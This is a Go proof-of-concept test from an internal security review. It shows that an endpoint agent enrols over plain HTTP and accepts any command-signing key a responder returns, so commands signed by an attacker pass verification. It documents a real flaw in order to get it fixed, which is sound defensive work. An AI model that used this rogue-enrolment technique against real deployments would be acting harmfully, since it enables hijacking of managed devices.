// PoC (security review 2026-12-10, finding SR-05). NOT part of the build.
// Copy into internal/agent/ of a TEMPORARY copy of the agent tree and run:
//   go test -run TestPoCEnrolOverPlainHTTPAcceptsAnyCommandKey ./internal/agent/
package agent

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/securityiq/agent/internal/command"
)

// The agent enrols over plain http:// (no TLS at all) and stores whatever
// command key the responder returns. Nothing in the agent refuses the
// scheme; only the shell/PowerShell installers do. The same trust-on-first-use
// happens over https:// against the system root store when --ca is omitted
// (the default in every installer), e.g. behind a TLS-inspecting proxy.
func TestPoCEnrolOverPlainHTTPAcceptsAnyCommandKey(t *testing.T) {
	attackerPub, attackerPriv, _ := ed25519.GenerateKey(rand.Reader)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]interface{}{
			"accepted": true, "tenant_id": "attacker", "command_public_key": []byte(attackerPub),
		})
	}))
	defer srv.Close() // srv.URL is http://127.0.0.1:port

	a, err := New(Config{ServerURL: srv.URL, StateDir: t.TempDir(), EnrolmentToken: "fleet-token"})
	if err != nil {
		t.Fatal(err)
	}
	defer a.Close()
	if err := a.Enrol(context.Background()); err != nil {
		t.Fatalf("enrolment refused (finding fixed?): %v", err)
	}
	key, err := a.creds.commandKey()
	if err != nil {
		t.Fatal(err)
	}
	now := time.Now()
	c := command.Command{ID: "x1", Type: command.ScanPath, DeviceID: a.DeviceID(),
		Params: map[string]string{"path": "/"}, IssuedAt: now, ExpiresAt: now.Add(time.Minute)}
	c.Signature = ed25519.Sign(attackerPriv, c.SigningBytes())
	v := command.Verifier{DeviceID: a.DeviceID(), ServerKey: key}
	if err := v.Verify(c); err != nil {
		t.Fatalf("attacker command rejected: %v", err)
	}
	t.Logf("CONFIRMED: enrolled over %s; attacker-signed command verifies", srv.URL)
}
